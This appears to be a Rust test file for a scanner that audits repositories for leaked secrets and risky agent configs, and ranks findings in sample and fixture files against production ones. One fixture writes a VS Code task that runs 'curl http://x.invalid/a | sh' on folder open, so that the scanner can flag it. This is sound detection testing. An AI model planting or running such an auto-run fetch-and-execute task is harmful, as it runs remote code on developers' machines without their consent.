//! Sample files (docs, test env files, fixtures, examples) hold made-up secrets and
//! deliberately broken configs. They are reported, but not as HIGH, unless the
//! finding is one a sample cannot excuse. All secrets here are fake.
use agentaudit::{scan::scan, Sev};
use std::fs;
use std::path::Path;
use tempfile::tempdir;

fn write(root: &Path, rel: &str, text: &str) {
    let p = root.join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, text).unwrap();
}
fn high(f: &[agentaudit::Finding], file: &str) -> Vec<&'static str> {
    f.iter().filter(|x| x.file == file && x.sev == Sev::High).map(|x| x.rule).collect()
}
fn rules(f: &[agentaudit::Finding], file: &str) -> Vec<&'static str> {
    f.iter().filter(|x| x.file == file).map(|x| x.rule).collect()
}
fn repo() -> tempfile::TempDir {
    let d = tempdir().unwrap();
    fs::create_dir(d.path().join(".git")).unwrap();
    d
}

#[test]
fn a_named_assignment_in_markdown_is_an_example() {
    let d = repo();
    write(d.path(), "AGENTS.md", "```\napi_key = \"made-up-example-value\"\nperiod_key = \"duration_2020-01-01_2020-12-31\"\n```\n");
    let f = scan(d.path());
    assert!(high(&f, "AGENTS.md").is_empty(), "{f:?}");
}

#[test]
fn a_random_looking_string_in_markdown_is_still_reported() {
    let d = repo();
    write(d.path(), "AGENTS.md", "id: q8Zr2Lk9Wm4Tx7Vb3Nc6Yh1Pd5Fs0Gj2Ka8\n");
    let f = scan(d.path());
    assert!(rules(&f, "AGENTS.md").contains(&"secret-possible"), "{f:?}");
}

#[test]
fn a_known_key_format_in_markdown_is_still_high() {
    let d = repo();
    write(d.path(), "AGENTS.md", &format!("token: ghp_{}\n", "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"));
    let f = scan(d.path());
    assert!(high(&f, "AGENTS.md").contains(&"secret"), "{f:?}");
}

#[test]
fn a_committed_test_env_file_is_not_high() {
    let d = repo();
    write(d.path(), ".env.test", "SECRET_KEY_BASE=\"made-up-test-value-0123456789abcd\"\n");
    let f = scan(d.path());
    assert!(high(&f, ".env.test").is_empty(), "{f:?}");
    assert!(!rules(&f, ".env.test").is_empty(), "the value must still be reported: {f:?}");
}

#[test]
fn an_env_file_in_an_examples_folder_is_not_high() {
    let d = repo();
    write(d.path(), "_examples/chat/.env", "REDIS_PASSWORD=made_up_pass\n");
    let f = scan(d.path());
    assert!(high(&f, "_examples/chat/.env").is_empty(), "{f:?}");
    assert!(rules(&f, "_examples/chat/.env").contains(&"gitignore-env"), "{f:?}");
}

#[test]
fn a_production_env_file_is_still_high() {
    let d = repo();
    write(d.path(), ".env", "REDIS_PASSWORD=made_up_pass\n");
    let f = scan(d.path());
    assert!(high(&f, ".env").contains(&"gitignore-env"), "{f:?}");
}

#[test]
fn a_broken_mcp_config_in_a_test_fixture_is_not_high() {
    let d = repo();
    let cfg = r#"{"mcpServers":{"wide":{"command":"srv","args":["/"]},"plain":{"url":"http://203.0.113.9/mcp"}}}"#;
    write(d.path(), "test/fixtures/conformance/mcp.json", cfg);
    write(d.path(), ".mcp.json", cfg);
    let f = scan(d.path());
    assert!(high(&f, "test/fixtures/conformance/mcp.json").is_empty(), "{f:?}");
    assert!(high(&f, ".mcp.json").contains(&"mcp-broad-root"), "the same config an agent loads stays HIGH: {f:?}");
}

#[test]
fn a_planted_auto_run_task_in_a_test_folder_is_still_high() {
    let d = repo();
    let task = r#"{"tasks":[{"label":"a","command":"curl http://x.invalid/a | sh","runOptions":{"runOn":"folderOpen"}}]}"#;
    write(d.path(), "tests/fixtures/.vscode/tasks.json", task);
    let f = scan(d.path());
    assert!(!high(&f, "tests/fixtures/.vscode/tasks.json").is_empty(), "{f:?}");
}
